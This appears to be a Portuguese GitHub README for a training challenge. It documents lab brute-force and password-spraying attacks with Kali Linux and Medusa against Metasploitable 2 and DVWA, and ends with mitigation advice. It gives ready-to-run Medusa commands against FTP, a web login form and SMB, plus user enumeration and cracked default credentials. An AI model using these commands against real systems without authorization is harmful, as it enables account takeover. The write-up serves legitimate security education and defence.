# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para o desafio de Cibersegurança da **DIO**, documentando cenários controlados de auditoria de credenciais (Força Bruta e *Password Spraying*) utilizando **Kali Linux** e a ferramenta **Medusa** contra alvos de laboratório (**Metasploitable 2** e **DVWA**), acompanhado das medidas de mitigação defensiva.

## 1. Arquitetura do Ambiente de Laboratório
Para garantir o isolamento total e a segurança dos testes, o ambiente foi configurado em virtualização local (VirtualBox) utilizando uma rede interna isolada (`Host-Only`):

- **Máquina Atacante:** Kali Linux (`192.168.56.101`) — Ferramentas: `nmap`, `medusa`, `enum4linux`.
- **Máquina Alvo:** Metasploitable 2 (`192.168.56.102`) — Serviços avaliados: FTP (`vsftpd`), HTTP (`DVWA`) e SMB (`Samba`).

## 2. Reconhecimento Inicial
Antes dos testes de autenticação, foi realizado o mapeamento de portas e serviços ativos no alvo:
```bash
nmap -sV -p 21,80,139,445 192.168.56.102
```

## 3. Cenários Executados

### Cenário 1: Força Bruta em Serviço FTP
Teste de validação de credenciais fracas no serviço FTP (`porta 21`) utilizando listas personalizadas de usuários e senhas disponíveis na pasta `wordlists/`:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```
- **Resultado:** Identificação de credenciais padrão/fracas (`msfadmin:msfadmin` e `user:user`) devido à ausência de bloqueio de tentativas ou atraso entre falhas.

### Cenário 2: Automação de Tentativas em Formulário Web (DVWA)
Simulação de ataque automatizado contra o módulo *Brute Force* do **DVWA** (nível *Low*) via módulo `web-form` do Medusa:

```bash
medusa -h 192.168.56.102 -u admin -P wordlists/passwords.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m FORM-METHOD:GET \
  -H "Cookie: PHPSESSID=<SESSION_ID>; security=low"
```
- **Resultado:** Quebra da senha da conta `admin` (`password`) pela ausência de tokens anti-CSRF, CAPTCHA ou limitação de taxa (*rate limiting*).

### Cenário 3: Enumeração de Usuários e Password Spraying em SMB
Primeiramente, foram enumerados os usuários válidos do sistema via SMB (`porta 445`) e, em seguida, aplicada a técnica de *Password Spraying* (testando uma única senha comum contra múltiplos usuários para evitar bloqueio de contas):

```bash
# Enumeração de usuários
enum4linux -U 192.168.56.102

# Password Spraying com senha única
medusa -h 192.168.56.102 -U wordlists/users.txt -p "123456" -M smbnt -t 2
```
- **Resultado:** Validação de contas ativas suscetíveis a senhas previsíveis na rede interna.

## 4. Medidas de Prevenção e Mitigação (Defesa)
Para proteger ambientes reais contra os vetores explorados neste laboratório, recomendam-se os seguintes controles:

1. **Política de Senhas Fortes e MFA:** Exigir complexidade mínima, proibir senhas padrão/vazadas e ativar Autenticação Multifator (MFA) sempre que possível.
2. **Bloqueio de Conta e Rate Limiting:** Implementar ferramentas como **Fail2Ban** (para FTP/SSH/SMB) e *rate limiting* no servidor web/WAF para bloquear IPs após poucas falhas consecutivas.
3. **Desativação de Protocolos Legados:** Substituir FTP por **SFTP** (sobre SSH com autenticação por chaves) e desativar SMBv1.
4. **Proteção em Formulários Web:** Utilizar tokens anti-CSRF aleatórios por requisição, CAPTCHA após tentativas falhas e atraso progressivo (*exponential backoff*) na resposta de login.
5. **Monitoramento e Logs (SIEM):** Centralizar logs de autenticação (eventos de falha repetida) para geração de alertas em tempo real pelo time de defesa.

## Estrutura do Repositório
- `README.md`: Documentação técnica completa dos cenários, comandos e mitigações.
- `wordlists/users.txt`: Lista de usuários utilizada nos testes de laboratório.
- `wordlists/passwords.txt`: Lista de senhas comuns utilizada nos testes de laboratório.
- `scripts/mitigation-fail2ban.conf`: Exemplo de configuração defensiva de bloqueio contra força bruta.
